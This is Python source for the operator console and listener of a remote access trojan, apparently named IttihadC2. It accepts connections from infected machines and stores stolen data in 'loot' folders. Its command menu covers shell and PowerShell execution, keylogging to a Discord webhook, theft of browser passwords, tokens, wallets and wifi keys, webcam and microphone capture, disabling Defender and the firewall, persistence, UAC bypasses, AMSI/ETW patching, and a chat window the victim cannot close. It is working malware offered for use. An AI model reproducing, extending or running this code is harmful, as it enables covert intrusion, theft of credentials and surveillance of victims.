import socket, threading, time, os, sys, base64, re, struct, subprocess, ctypes, select, ipaddress
import config
import builder_core
import ui
from core.proto import send, recv

CLIENTS = {}
LOCK = threading.Lock()
EVENTS = {"ver": 0, "msg": None}
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
LOOT = os.path.join(BASE_DIR, "loot")
LOOT_SCREENSHOTS = os.path.join(LOOT, "Screenshots")
LOOT_GRABBERS = os.path.join(LOOT, "Grabbers")
LOOT_FILES = os.path.join(LOOT, "Files")
LOOT_WEBCAM = os.path.join(LOOT, "Webcam")
for _loot_dir in (LOOT, LOOT_SCREENSHOTS, LOOT_GRABBERS, LOOT_FILES, LOOT_WEBCAM):
    os.makedirs(_loot_dir, exist_ok=True)
HOST_DB = os.path.join(BASE_DIR, "host.db")
BLOCKED_DB = os.path.join(BASE_DIR, "blocked.db")

PORTS = []
LISTEN_PORT = {"value": config.PORT}
ADVERT_HOST = {"value": config.HOST}


def _fmt_hostport(host, port):
    if ":" in host and not host.startswith("["):
        host = f"[{host}]"
    return f"{host}:{port}"


def _save_listen(host, port):
    try:
        with open(HOST_DB, "w", encoding="utf-8") as f:
            f.write(_fmt_hostport(host, port) + "\n")
        return True
    except OSError:
        return False


def _load_listen():
    try:
        with open(HOST_DB, "r", encoding="utf-8") as f:
            raw = f.read().strip().splitlines()[0].strip()
    except (OSError, IndexError):
        return None
    host, port = _parse_listen(raw)
    if host is None:
        return None
    if host in ("127.0.0.1", "localhost", "0.0.0.0", "::", "::1"):
        host = _public_ip()
    return host, port


BLOCK_LOCK = threading.Lock()


def _read_blocked():
    try:
        with open(BLOCKED_DB, "r", encoding="utf-8") as f:
            out = []
            for ln in f:
                ip = ln.strip()
                if ip and ip not in out:
                    out.append(ip)
            return out
    except OSError:
        return []


def _write_blocked(ips):
    tmp = BLOCKED_DB + ".tmp"
    try:
        with open(tmp, "w", encoding="utf-8") as f:
            for ip in ips:
                f.write(ip + "\n")
        os.replace(tmp, BLOCKED_DB)
        return True
    except OSError:
        try:
            os.remove(tmp)
        except OSError:
            pass
        return False


def _norm_ip(raw):
    try:
        return str(ipaddress.ip_address((raw or "").strip()))
    except ValueError:
        return None


def blocked_ips():
    with BLOCK_LOCK:
        return _read_blocked()


def is_blocked(ip):
    norm = _norm_ip(ip) or str(ip)
    with BLOCK_LOCK:
        return norm in _read_blocked()


def add_blocked(raw):
    ip = _norm_ip(raw)
    if not ip:
        return None
    with BLOCK_LOCK:
        ips = _read_blocked()
        if ip not in ips:
            ips.append(ip)
            _write_blocked(ips)
    return ip


def remove_blocked(ip):
    with BLOCK_LOCK:
        ips = _read_blocked()
        if ip in ips:
            ips.remove(ip)
            _write_blocked(ips)
            return True
        return False


def kick_blocked(ip):
    with LOCK:
        victims = [c for c in CLIENTS.values() if c.addr[0] == ip]
    for c in victims:
        c.alive = False
        try:
            c.sock.shutdown(socket.SHUT_RDWR)
        except Exception:
            pass
        try:
            c.sock.close()
        except Exception:
            pass


def _detect_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"

class Client:
    def __init__(self, sock, addr, meta):
        self.sock = sock
        self.addr = addr
        self.meta = meta
        self.fp = meta.get("fp", "unknown")
        self.id = f"{addr[0]}:{addr[1]}"
        self.user = meta.get("user") or self.fp.split("@")[0]
        host = self.fp.split(" [")[0].split("@")
        self.host = host[1] if len(host) > 1 else "host"
        self.cmds = meta.get("cmds", [])
        self.alive = True
        self.elevated = bool(meta.get("admin", False))
        self._seq = 0
        self._ask_lock = threading.Lock()

    @property
    def tag(self):
        return f"{self.user}@{self.host}"

    def ask(self, cmd, args=None):
        with self._ask_lock:
            self._seq += 1
            rid = self._seq
            send(self.sock, {"cmd": cmd, "args": args or [], "id": rid})
            while self.alive:
                res = recv(self.sock)
                if res is None:
                    self.alive = False
                    raise ConnectionError("session closed")
                if res.get("id") in (None, rid):
                    return res

def bump(msg):
    with LOCK:
        EVENTS["ver"] += 1
        EVENTS["msg"] = msg

def count_clients():
    with LOCK:
        return len(CLIENTS)

def snapshot():
    with LOCK:
        return list(CLIENTS.values())

def handle(sock, addr):
    if is_blocked(addr[0]):
        try:
            sock.close()
        except Exception:
            pass
        return
    try:
        meta = recv(sock)
    except Exception:
        sock.close()
        return
    if not meta or meta.get("token") != config.REQ_TOKEN:
        sock.close()
        return
    c = Client(sock, addr, meta)
    with LOCK:
        CLIENTS[c.id] = c
    bump(f"{ui.ok('session')} {c.id}  {c.fp}  ({len(c.cmds)} cmds)")
    while c.alive:
        try:
            ready, _, _ = select.select([sock], [], [], 0.4)
            if ready:
                peek = sock.recv(1, socket.MSG_PEEK)
                if not peek:
                    c.alive = False
                    break
        except (OSError, ValueError):
            c.alive = False
            break
    try:
        sock.close()
    except Exception:
        pass
    with LOCK:
        CLIENTS.pop(c.id, None)
    bump(f"{ui.err('session dropped')} {c.id}")

def listener(port):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind(("0.0.0.0", port))
    except OSError:
        return False
    srv.listen(64)
    if port not in PORTS:
        PORTS.append(port)
    def loop():
        while True:
            try:
                sock, addr = srv.accept()
            except OSError:
                break
            threading.Thread(target=handle, args=(sock, addr), daemon=True).start()
    threading.Thread(target=loop, daemon=True).start()
    return True

def victim_slug(c):
    if isinstance(c, str):
        raw = c
    else:
        raw = str(getattr(c, "tag", "") or "")
        if not raw:
            raw = f"{getattr(c, 'user', '')}@{getattr(c, 'host', '')}".strip("@")
    raw = re.sub(r'[<>:"/\\|?*\x00-\x1f]+', "_", raw).strip(" .")
    return raw[:80] or "unknown"

def save_blob(prefix, ext, data, folder="Files", victim=None):
    dest = os.path.join(LOOT, folder)
    if victim:
        dest = os.path.join(dest, victim_slug(victim))
    os.makedirs(dest, exist_ok=True)
    base = f"{prefix}_{time.strftime('%Y%m%d_%H%M%S')}"
    path = os.path.join(dest, f"{base}.{ext}")
    i = 2
    while os.path.exists(path):
        path = os.path.join(dest, f"{base}_{i}.{ext}")
        i += 1
    with open(path, "wb") as f:
        f.write(data)
    return path

def _open_file(path):
    try:
        if os.name == "nt":
            os.startfile(path)
            return True
    except Exception:
        pass
    return False

CATEGORIES = [
    ("System", "machine info, elevation, screen and keys", [
        ("sysinfo", "host, os, user, hardware, network, uptime", []),
        ("env", "environment variables", []),
        ("isadmin", "check if payload is elevated", []),
        ("elevate", "relaunch payload as administrator", []),
        ("screenshot", "capture all screens at max quality", []),
        ("keylogger", "keystroke logger -> discord webhook", [("Webhook URL", "https://discord.com/api/webhooks/...", True)]),
    ]),
    ("Shell & Files", "command execution and file manager", [
        ("shell", "run cmd.exe command", [("Command", "full cmd.exe command line", True)]),
        ("psh", "run encoded PowerShell script", [("Script", "PowerShell script or command", True)]),
        ("ls", "list directory", [("Path", "leave empty for current directory", False)]),
        ("cd", "change directory", [("Path", "leave empty to show current directory", False)]),
        ("pwd", "print working directory", []),
        ("cat", "read text file", [("File", "path relative to remote cwd", True)]),
        ("find", "search files by pattern", [("Pattern", "glob pattern, default *", False), ("Base path", "leave empty for remote cwd", False)]),
        ("hash", "md5 / sha256 / size of a file", [("File", "path to file", True)]),
        ("cp", "copy file or directory", [("Source", "source path", True), ("Destination", "destination path", True)]),
        ("mv", "move file or directory", [("Source", "source path", True), ("Destination", "destination path", True)]),
        ("mkdir", "create directory", [("Path", "directory to create", True)]),
        ("rm", "delete file or directory", [("Path", "target to remove", True)]),
        ("drives", "list drives and free space", []),
    ]),
    ("Transfer", "download and upload files", [
        ("download", "pull file from target into loot/Files", [("Remote path", "full path on target", True)]),
        ("upload", "push local file to target", [("Remote path", "destination path on target", True), ("Local file", "file on this machine", True)]),
    ]),
    ("Processes", "process control and network", [
        ("ps", "list running processes", []),
        ("kill", "terminate process by pid", [("PID", "process id from ps", True)]),
        ("killname", "terminate process by image name", [("Image", "e.g. chrome.exe", True)]),
        ("start", "start a program on target", [("Program", "full exe path + args", True)]),
        ("netstat", "active connections with pids", []),
    ]),
    ("Network & Clipboard", "wifi, firewall and clipboard", [
        ("wifi", "list saved wifi profiles", []),
        ("wifipw", "dump wifi passwords (all if ssid empty)", [("SSID", "leave empty for every saved profile", False)]),
        ("wifiscan", "show wireless interfaces", []),
        ("firewall", "disable firewall profiles", []),
        ("clipget", "read target clipboard", []),
    ]),
    ("Stealer & Grabber", "passwords, tokens, wallets, full harvest", [
        ("steal", "browser, discord, wallet, telegram, wifi, games", [("Scope", "empty = all, or: browser discord wallet telegram wifi games", False)]),
        ("grab", "full grabber: files, system, screenshot, webcam, everything", [("Webhook (optional)", "leave empty to save to server loot only", False)]),
        ("tokens", "extract discord tokens", []),
    ]),
    ("Defense & UAC", "antivirus, persistence and bypass", [
        ("avcheck", "defender status", []),
        ("avlist", "installed antivirus products", []),
        ("avexcl", "list defender exclusions", []),
        ("avoff", "disable defender and exclusions", []),
        ("wpstop", "defender preference tweaks", []),
        ("persist", "install persistence (run, startup, task)", [("Modes", "empty=all or: run startup task", False)]),
        ("unpersist", "remove all persistence entries", []),
        ("uacbypass", "fodhelper elevated command", [("Command", "command to run elevated", True)]),
        ("uacbypass2", "sdclt elevated command", [("Command", "command to run elevated", True)]),
        ("uacbypass3", "computerdefaults elevated command", [("Command", "command to run elevated", True)]),
    ]),
    ("Evasion", "amsi, etw, callbacks and sandbox checks", [
        ("amsi", "patch amsi.dll AmsiScanBuffer", []),
        ("etw", "patch ntdll EtwEventWrite", []),
        ("blockdlls", "block non-Microsoft DLLs in process", []),
        ("sandbox", "check for sandbox / VM indicators", []),
        ("integrity", "show process integrity level", []),
    ]),
    ("Power & Fun", "power, volume, display and desktop", [
        ("shutdown", "shut down the target", []),
        ("restart", "restart the target", []),
        ("logoff", "sign out current user", []),
        ("lock", "lock workstation", []),
        ("sleep", "put target to sleep", []),
        ("monoff", "turn monitor off", []),
        ("monon", "turn monitor on", []),
        ("volup", "volume up", [("Steps", "default 5", False)]),
        ("voldown", "volume down", [("Steps", "default 5", False)]),
        ("mute", "toggle mute", []),
        ("msgbox", "show message box (text or title|text)", [("Text", "message, or title|message", True)]),
        ("openurl", "open url in default browser", [("URL", "https://...", True)]),
        ("wallpaper", "set desktop wallpaper from image", [("Image path", "path to image on target", True)]),
    ]),
    ("Exit to Main", "leave this client and return to Main menu", None),
    ("Client Settings", "restart, update, uninstall or close the payload", [
        ("client_restart", "Restart: relaunch the payload on victim", []),
        ("client_update", "Update: replace payload with a new .exe", [("New .exe", "path to the new .exe on this PC", True)]),
        ("client_uninstall", "Uninstall: remove payload and persistence from victim", []),
        ("client_close", "Close: terminate payload on victim", []),
    ]),
]

CMD_DISPLAY = {"client_restart": "Restart", "client_update": "Update",
               "client_uninstall": "Uninstall", "client_close": "Close",
               "chat": "Chat", "bsod": "BSOD",
               "forkbomb": "Fork Bomb", "killav": "Kill AV", "critkill": "Crash System"}

class EventReturn(Exception):
    pass

def _guard(seen):
    if EVENTS["ver"] != seen:
        raise EventReturn()

def grid_nav(sel, key, n, cols=3):
    if n <= 1:
        return 0
    if key == "left":
        return (sel - 1) % n
    if key == "right":
        return (sel + 1) % n
    col = sel % cols
    row = sel // cols
    rows = (n + cols - 1) // cols
    if key == "up":
        if row > 0:
            return (row - 1) * cols + col
        last = (rows - 1) * cols + col
        return last if last < n else n - 1
    if key == "down":
        down = (row + 1) * cols + col
        if row + 1 < rows and down < n:
            return down
        return col if col < n else n - 1
    return sel

def main_nav(sel, key, n=None):
    n = n or len(ui.MAIN_NAMES)
    if sel == ui.D_INDEX:
        if key == "up":
            return n - 1
        return sel
    if key == "down":
        if sel >= ((n - 1) // 3) * 3:
            return ui.D_INDEX
        return grid_nav(sel, key, n)
    if key == "left" and sel == 0:
        return sel
    if key == "right" and sel == n - 1:
        return sel
    return grid_nav(sel, key, n)

def allow_port(port):
    if os.name != "nt":
        return False
    rule = f"IttihadC2 TCP {port}"
    args = ["advfirewall", "firewall", "add", "rule", f"name={rule}",
            "dir=in", "action=allow", "protocol=TCP", f"localport={port}"]
    for rn in (rule, f"IttihadRAT TCP {port}"):
        try:
            chk = subprocess.run(["netsh", "advfirewall", "firewall", "show", "rule", f"name={rn}"],
                                 capture_output=True, creationflags=0x08000000, timeout=20)
            if chk.returncode == 0:
                return True
        except Exception:
            pass
    try:
        r = subprocess.run(["netsh"] + args, capture_output=True,
                           creationflags=0x08000000, timeout=20)
        if r.returncode == 0:
            return True
    except Exception:
        pass
    try:
        rc = ctypes.windll.shell32.ShellExecuteW(None, "runas", "netsh",
                                                 subprocess.list2cmdline(args), None, 0)
        return rc > 32
    except Exception:
        return False

def build_args(cmd, values):
    if cmd == "upload":
        dest, local = values
        with open(os.path.expandvars(local), "rb") as f:
            raw = f.read()
        return [dest, base64.b64encode(raw).decode()]
    if cmd == "client_update":
        path = os.path.expandvars(os.path.expanduser(values[0].strip().strip('"')))
        if not os.path.isfile(path):
            raise ValueError(f"file not found: {path}")
        if not path.lower().endswith(".exe"):
            raise ValueError("file must be a .exe")
        with open(path, "rb") as f:
            raw = f.read()
        if len(raw) < 64 or raw[:2] != b"MZ" or len(raw) > 45 * 1024 * 1024:
            raise ValueError("invalid or too large .exe (max 45 MB)")
        return [os.path.basename(path), base64.b64encode(raw).decode()]
    if cmd == "find":
        pat, base = values
        if base:
            return [pat or "*", base]
        return [pat] if pat else []
    return [v for v in values if v != ""]

def exec_command(c, cmd, args):
    res = c.ask(cmd, args)
    if not res.get("ok", False):
        return False, [res.get("error", "command failed")]
    slug = victim_slug(c)
    if cmd == "screenshot" and "data" in res:
        path = save_blob("shot", res.get("format", "png"), base64.b64decode(res["data"]), "Screenshots", c)
        _open_file(os.path.join(LOOT_SCREENSHOTS, slug))
        return True, [f"saved screenshot -> {path}"]
    if cmd == "webcam":
        items = res.get("items") or []
        lines = []
        for it in items:
            try:
                raw = base64.b64decode(it.get("data") or "")
            except Exception:
                continue
            if not raw:
                continue
            stem = re.sub(r"[^\w.-]+", "_", str(it.get("name") or "cam")).rsplit(".", 1)[0] or "cam"
            path = save_blob(stem[:40], re.sub(r"[^\w]+", "", str(it.get("format") or "bmp"))[:8] or "bmp",
                             raw, "Webcam", c)
            lines.append(f"saved webcam -> {path} ({len(raw)} bytes)")
        if not lines:
            return False, ["webcam returned no usable frames"]
        _open_file(os.path.join(LOOT_WEBCAM, slug))
        return True, lines
    if "data" in res and res.get("name"):
        nm = res["name"]
        stem, _, ext = nm.rpartition(".")
        if not stem:
            stem, ext = nm, "bin"
        stem = re.sub(r"[^\w.-]+", "_", stem)[:48] or cmd
        folder = "Grabbers" if cmd in ("grab", "steal", "tokens") else "Files"
        path = save_blob(stem, re.sub(r"[^\w]+", "", ext)[:8] or "bin", base64.b64decode(res["data"]), folder, c)
        head = f"saved {cmd} -> {path} ({res.get('size')} bytes)"
        for key in ("stats", "count"):
            if key in res:
                head += f"  {key}={res[key]}"
        return True, [head]
    out = res.get("output")
    if out is None:
        rest = {k: v for k, v in res.items() if k not in ("ok", "data")}
        if rest:
            return True, [f"{k:<10} {v}" for k, v in rest.items()]
        return True, []
    if isinstance(out, dict):
        return True, [f"{k:<10} {v}" for k, v in out.items()]
    return True, str(out).splitlines()

def collect_inputs(c, cat, cmd, desc, fields, seen):
    values = []
    for idx, (label, hint, required) in enumerate(fields):
        buf = ""
        pos = 0
        error = None
        dirty = True
        while True:
            if dirty:
                ui.draw(ui.input_frame(c, ["control panel", cat, cmd], desc, [(f[0], f[1]) for f in fields], values, idx, buf, error, pos))
                dirty = False
            _guard(seen)
            try:
                key = ui.read_raw(0.08)
            except KeyboardInterrupt:
                ui.clipboard_set(buf)
                dirty = True
                continue
            _guard(seen)
            if key is None:
                continue
            had_error = error is not None
            error = None
            if key == "\x16":
                pasted = ui.clipboard_get().replace("\r\n", " ").replace("\n", " ").replace("\r", " ")
                if pasted:
                    buf = buf[:pos] + pasted + buf[pos:]
                    pos += len(pasted)
                    dirty = True
                continue
            if key == "enter":
                val = buf.strip()
                if required and not val:
                    error = f"{label.lower()} is required"
                    dirty = True
                    continue
                break
            if key == "esc":
                return None
            if key == "left":
                pos = max(0, pos - 1)
                dirty = True
                continue
            if key == "right":
                pos = min(len(buf), pos + 1)
                dirty = True
                continue
            if key == "home":
                pos = 0
                dirty = True
                continue
            if key == "end":
                pos = len(buf)
                dirty = True
                continue
            if key == "backspace":
                if pos > 0:
                    buf = buf[:pos - 1] + buf[pos:]
                    pos -= 1
                    dirty = True
                elif buf:
                    dirty = True
                elif had_error:
                    error = None
                    dirty = True
                else:
                    return None
                continue
            if key == "delete":
                if pos < len(buf):
                    buf = buf[:pos] + buf[pos + 1:]
                    dirty = True
                elif had_error:
                    dirty = True
                continue
            if isinstance(key, str) and len(key) == 1 and key >= " " and key != "\x7f":
                buf = buf[:pos] + key + buf[pos:]
                pos += 1
                dirty = True
            elif had_error:
                dirty = True
        values.append(val)
    return values

MIC_SECONDS = 5.0


def _wav_parse(raw):
    if len(raw) < 44 or raw[:4] != b"RIFF" or raw[8:12] != b"WAVE":
        return None
    fmt, data = None, b""
    pos = 12
    while pos + 8 <= len(raw):
        cid = raw[pos:pos + 4]
        size = struct.unpack("<I", raw[pos + 4:pos + 8])[0]
        body = raw[pos + 8:pos + 8 + size]
        pos += 8 + size + (size & 1)
        if cid == b"fmt " and len(body) >= 16:
            fmt = body
        elif cid == b"data":
            data += body
    if fmt is None or not data:
        return None
    return fmt, data


def _wav_build(fmt, pcm):
    fpad = b"\x00" if len(fmt) & 1 else b""
    dpos = b"\x00" if len(pcm) & 1 else b""
    fmt_chunk = b"fmt " + struct.pack("<I", len(fmt)) + fmt + fpad
    data_chunk = b"data" + struct.pack("<I", len(pcm)) + pcm + dpos
    return b"RIFF" + struct.pack("<I", 4 + len(fmt_chunk) + len(data_chunk)) + b"WAVE" + fmt_chunk + data_chunk


def mic_flow(c, seen):
    res = c.ask("micdev", [])
    if not res.get("ok") and "unknown" in str(res.get("error", "")).lower():
        res = c.ask("audio_devices", [])
    if not res.get("ok"):
        return False, [res.get("error", "device list failed")]
    devs = []
    for ln in str(res.get("output") or "").splitlines():
        m = re.match(r"^(\d+)\s+(.*)$", ln.strip())
        if m:
            devs.append((int(m.group(1)), m.group(2)))
    if not devs:
        return False, ["no capture devices found"]
    sel = 0
    dirty = True
    while True:
        _guard(seen)
        if dirty:
            ui.draw(ui.mic_pick_frame(c, devs, sel))
            dirty = False
        key = ui.read_key(0.08)
        if key is None:
            continue
        if key in ("up", "left"):
            sel = (sel - 1) % len(devs)
            dirty = True
            continue
        if key in ("down", "right"):
            sel = (sel + 1) % len(devs)
            dirty = True
            continue
        if key in ("esc", "q", "backspace"):
            return False, ["cancelled"]
        if key == "enter":
            break
    dev, name = devs[sel]
    r = c.ask("mic_start", [str(dev)])
    if not r.get("ok"):
        return False, [r.get("error", "mic start failed")]
    slug = victim_slug(c)
    fmt = None
    pcm = bytearray()
    rate, align = 0, 0
    seconds = 0.0
    err = None
    misses = 0
    deadline = time.time() + MIC_SECONDS + 8.0
    last_draw = 0.0
    try:
        ui.draw(ui.mic_rec_frame(c, name, 0.0, MIC_SECONDS))
        while seconds < MIC_SECONDS and time.time() < deadline:
            _guard(seen)
            res = c.ask("mic_next", [])
            if not res.get("ok"):
                if "no audio" in str(res.get("error", "")).lower():
                    misses += 1
                    if misses >= 12:
                        err = "microphone produced no audio"
                        break
                    continue
                err = res.get("error", "microphone stream failed")
                break
            misses = 0
            if not res.get("data"):
                continue
            part = _wav_parse(base64.b64decode(res["data"]))
            if not part:
                continue
            if fmt is None:
                fmt, chunk = part
                try:
                    _tag, _ch, rate, _br, align, _bits = struct.unpack("<HHIIHH", fmt[:16])
                except Exception:
                    fmt, rate, align = None, 0, 0
                    continue
                if not rate or not align:
                    fmt, rate, align = None, 0, 0
                    continue
            else:
                chunk = part[1]
            pcm.extend(chunk)
            seconds = len(pcm) / float(rate * align) if rate and align else 0.0
            now = time.time()
            if now - last_draw >= 0.15 or seconds >= MIC_SECONDS:
                last_draw = now
                ui.draw(ui.mic_rec_frame(c, name, min(seconds, MIC_SECONDS), MIC_SECONDS))
            if seconds >= MIC_SECONDS:
                break
    finally:
        try:
            c.ask("mic_stop", [])
        except Exception:
            pass
    if fmt is None or not pcm or not rate or not align:
        return False, [err or "no audio captured"]
    target = int(rate * align * MIC_SECONDS)
    pcm = bytes(pcm[:target])
    wav = _wav_build(fmt, pcm)
    path = save_blob(f"mic_{slug}", "wav", wav, "Mic", slug)
    return True, [f"saved mic -> {path} ({len(pcm) / float(rate * align):.1f}s, {len(pcm)} bytes)"]


def chat_flow(c, seen):
    trail = ["control panel", "malicious", "Chat"]
    ui.draw(ui.status_frame(c, trail, f"opening chat on {c.tag}..."))
    r = c.ask("chat_open", [])
    if not r.get("ok"):
        return False, [r.get("error", "chat open failed")]
    msgs = [("sys", "chat opened - the victim cannot close this window")]
    buf, pos = "", 0
    dirty = True
    last_poll = 0.0
    sent = 0
    try:
        while True:
            _guard(seen)
            now = time.time()
            if now - last_poll >= 0.3:
                last_poll = now
                r = c.ask("chat_recv", [])
                _guard(seen)
                if r.get("ok") and r.get("output"):
                    for ln in str(r["output"]).splitlines():
                        ln = ln.strip()
                        if ln:
                            msgs.append(("victim", ln))
                            dirty = True
            if dirty:
                ui.draw(ui.chat_frame(c, trail, msgs, buf, pos))
                dirty = False
            try:
                key = ui.read_raw(0.06)
            except KeyboardInterrupt:
                continue
            if key is None:
                continue
            if key == "enter":
                text = buf.strip()
                if not text:
                    continue
                r = c.ask("chat_send", [text])
                _guard(seen)
                if r.get("ok"):
                    msgs.append(("you", text))
                    sent += 1
                    buf, pos = "", 0
                else:
                    msgs.append(("sys", "send failed: " + str(r.get("error", "error"))))
                dirty = True
                last_poll = 0.0
                continue
            if key == "esc":
                break
            if key == "\x16":
                pasted = ui.clipboard_get().replace("\r\n", " ").replace("\n", " ").replace("\r", " ")
                pasted = "".join(ch if ch >= " " else " " for ch in pasted)
                if pasted:
                    buf = buf[:pos] + pasted + buf[pos:]
                    pos += len(pasted)
                    dirty = True
                continue
            if key == "left":
                pos = max(0, pos - 1)
                dirty = True
                continue
            if key == "right":
                pos = min(len(buf), pos + 1)
                dirty = True
                continue
            if key == "home":
                pos = 0
                dirty = True
                continue
            if key == "end":
                pos = len(buf)
                dirty = True
                continue
            if key == "backspace":
                if pos > 0:
                    buf = buf[:pos - 1] + buf[pos:]
                    pos -= 1
                    dirty = True
                continue
            if key == "delete":
                if pos < len(buf):
                    buf = buf[:pos] + buf[pos + 1:]
                    dirty = True
                continue
            if isinstance(key, str) and len(key) == 1 and key >= " " and key != "\x7f":
                buf = buf[:pos] + key + buf[pos:]
                pos += 1
                dirty = True
    finally:
        try:
            c.ask("chat_close", [])
        except Exception:
            pass
    received = sum(1 for who, _ in msgs if who == "victim")
    return True, [f"chat ended ({sent} sent, {received} received)"]


def wait_result(c, trail, ok_flag, lines, seen):
    offset = 0
    body = 4
    dirty = True
    while True:
        _guard(seen)
        if dirty:
            status = ui.ok(f"{trail[-1]} completed") if ok_flag else ui.err(f"{trail[-1]} failed")
            frame, body = ui.result_frame(c, trail, status, lines, offset)
            offset = max(0, min(offset, max(0, len(lines) - body)))
            ui.draw(frame)
            dirty = False
        try:
            key = ui.read_key(0.1)
        except KeyboardInterrupt:
            shown = lines[offset:offset + body]
            ui.clipboard_set("\n".join(shown))
            dirty = True
            continue
        if key is None:
            continue
        if key in ("up", "k"):
            offset -= 1
            dirty = True
        elif key in ("down", "j"):
            offset += 1
            dirty = True
        elif key == "pgup":
            offset -= body
            dirty = True
        elif key == "pgdn":
            offset += body
            dirty = True
        elif key == "home":
            offset = 0
            dirty = True
        elif key == "end":
            offset = len(lines)
            dirty = True
        elif key in ("enter", "esc", "backspace", "q"):
            return

def category_loop(c, idx, seen):
    name, desc, cmds = CATEGORIES[idx]
    items = [(CMD_DISPLAY.get(cmd, cmd), cdesc) for cmd, cdesc, _ in cmds]
    sel = 0
    notice = None
    dirty = True
    while True:
        if dirty:
            ui.draw(ui.category_frame(c, name, items, sel, notice))
            notice = None
            dirty = False
        _guard(seen)
        key = ui.read_key(0.08)
        _guard(seen)
        if key is None:
            continue
        if key in ("up", "down", "left", "right"):
            sel = grid_nav(sel, key, len(items))
            dirty = True
            continue
        if key in ("esc", "backspace", "q", "0"):
            return None
        action = None
        if isinstance(key, tuple) and key and key[0] == "click":
            action = key[1]
        elif key == "enter":
            action = sel
        elif key.isdigit():
            action = int(key) - 1
        if action is None or not (0 <= action < len(items)):
            continue
        cmd, cdesc, fields = cmds[action]
        label = CMD_DISPLAY.get(cmd, cmd)
        if not fields:
            trail = ["control panel", name, label]
            ui.draw(ui.status_frame(c, trail, f"running {label} on {c.tag}..."))
            try:
                if cmd == "mic":
                    ok_flag, lines = mic_flow(c, seen)
                elif cmd == "chat":
                    ok_flag, lines = chat_flow(c, seen)
                else:
                    ok_flag, lines = exec_command(c, cmd, [])
            except (ConnectionError, OSError) as e:
                if not c.alive:
                    raise EventReturn()
                ok_flag, lines = False, [str(e)]
            except Exception as e:
                ok_flag, lines = False, [str(e)]
            if ok_flag and (len(lines) > 2 or sum(len(str(l)) for l in lines) > 140):
                wait_result(c, trail, ok_flag, lines, seen)
                notice = None
            elif ok_flag:
                detail = f" ({lines[0]})" if lines and lines[0] else ""
                notice = ui.ok(f"{label} completed{detail}")
            else:
                detail = lines[0] if lines else "failed"
                notice = ui.err(f"{label} failed: {detail}")
            dirty = True
            continue
        values = []
        if fields:
            values = collect_inputs(c, name, cmd, cdesc, fields, seen)
            if values is None:
                dirty = True
                continue
        try:
            args = build_args(cmd, values)
        except Exception as e:
            notice = ui.err(f"{label}: {e}")
            dirty = True
            continue
        trail = ["control panel", name, label]
        ui.draw(ui.status_frame(c, trail, f"running {label} on {c.tag}..."))
        try:
            ok_flag, lines = exec_command(c, cmd, args)
        except (ConnectionError, OSError) as e:
            if not c.alive:
                raise EventReturn()
            ok_flag, lines = False, [str(e)]
        except Exception as e:
            ok_flag, lines = False, [str(e)]
        if fields:
            wait_result(c, trail, ok_flag, lines, seen)
        else:
            if ok_flag:
                detail = f" ({lines[0]})" if lines and lines[0] else ""
                notice = ui.ok(f"{cmd} completed{detail}")
            else:
                detail = lines[0] if lines else "failed"
                notice = ui.err(f"{cmd} failed: {detail}")
        dirty = True

def session_loop(c, seen):
    sel = 0
    notice = None
    dirty = True
    options = [(name, desc) for name, desc, _ in CATEGORIES]
    while c.alive:
        if dirty:
            ui.draw(ui.session_frame(c, options, sel, notice))
            notice = None
            dirty = False
        _guard(seen)
        key = ui.read_key(0.08)
        _guard(seen)
        if key is None:
            continue
        if key in ("up", "down", "left", "right"):
            sel = grid_nav(sel, key, len(options))
            dirty = True
            continue
        if key in ("esc", "backspace", "q", "0"):
            return
        action = None
        if isinstance(key, tuple) and key and key[0] == "click":
            action = key[1]
        elif key == "enter":
            action = sel
        elif key.isdigit():
            action = int(key) - 1
        if action is None or not (0 <= action < len(options)):
            continue
        if CATEGORIES[action][2] is None:
            return
        category_loop(c, action, seen)
        dirty = True

def clients_page():
    sel = 0
    notice = None
    seen = EVENTS["ver"]
    dirty = True
    while True:
        if dirty:
            clients = snapshot()
            if sel >= len(clients):
                sel = max(0, len(clients) - 1)
            ui.draw(ui.clients_frame(clients, sel, notice))
            notice = None
            dirty = False
        _guard(seen)
        key = ui.read_key(0.1)
        _guard(seen)
        if key is None:
            continue
        n = len(clients)
        if isinstance(key, tuple) and key and key[0] == "click":
            if n and 0 <= key[1] < n:
                session_loop(clients[key[1]], seen)
                return
            continue
        if key == "up":
            if n:
                sel = (sel - 1) % n
                dirty = True
            continue
        if key == "down":
            if n:
                sel = (sel + 1) % n
                dirty = True
            continue
        if key in ("esc", "backspace", "d", "q"):
            return
        if key == "enter":
            if n:
                session_loop(clients[sel], seen)
                return
            continue

def block_prompt():
    ui.draw(ui.block_intro_frame())
    try:
        raw = ui.ask("IP to block")
    except ui.AskCancelled:
        return ui.info("cancelled")
    ip = add_blocked(raw)
    if not ip:
        return ui.err("invalid IP address")
    kick_blocked(ip)
    return ui.ok(f"blocked {ip} - this address can never connect")

def unblock_page():
    sel = 0
    notice = None
    dirty = True
    while True:
        ips = blocked_ips()
        if sel >= len(ips):
            sel = max(0, len(ips) - 1)
        if dirty:
            ui.draw(ui.blocked_frame(ips, sel, notice))
            notice = None
            dirty = False
        key = ui.read_key(0.1)
        if key is None:
            continue
        if key == "up":
            if ips:
                sel = (sel - 1) % len(ips)
                dirty = True
            continue
        if key == "down":
            if ips:
                sel = (sel + 1) % len(ips)
                dirty = True
            continue
        if key in ("esc", "backspace", "q", "enter"):
            if not ips or key in ("esc", "backspace", "q"):
                return ui.info("no blocked IPs") if not ips else None
        if not ips:
            continue
        if isinstance(key, str) and len(key) == 1 and key in "123456789":
            idx = int(key) - 1
            if idx < len(ips):
                sel = idx
                dirty = True
            continue
        if key != "enter":
            continue
        ip = ips[sel]
        if remove_blocked(ip):
            notice = ui.ok(f"unblocked {ip}")
        dirty = True

def blocked_page():
    options = [
        ("Block IP", "block an IP address from ever connecting"),
        ("Unblock", "pick an IP from blocked.db and remove it"),
    ]
    sel = 0
    notice = None
    dirty = True
    while True:
        if dirty:
            ui.draw(ui.block_menu_frame(options, sel, notice))
            notice = None
            dirty = False
        key = ui.read_key(0.1)
        if key is None:
            continue
        if key == "up":
            sel = (sel - 1) % len(options)
            dirty = True
            continue
        if key == "down":
            sel = (sel + 1) % len(options)
            dirty = True
            continue
        if key in ("esc", "backspace", "q"):
            return
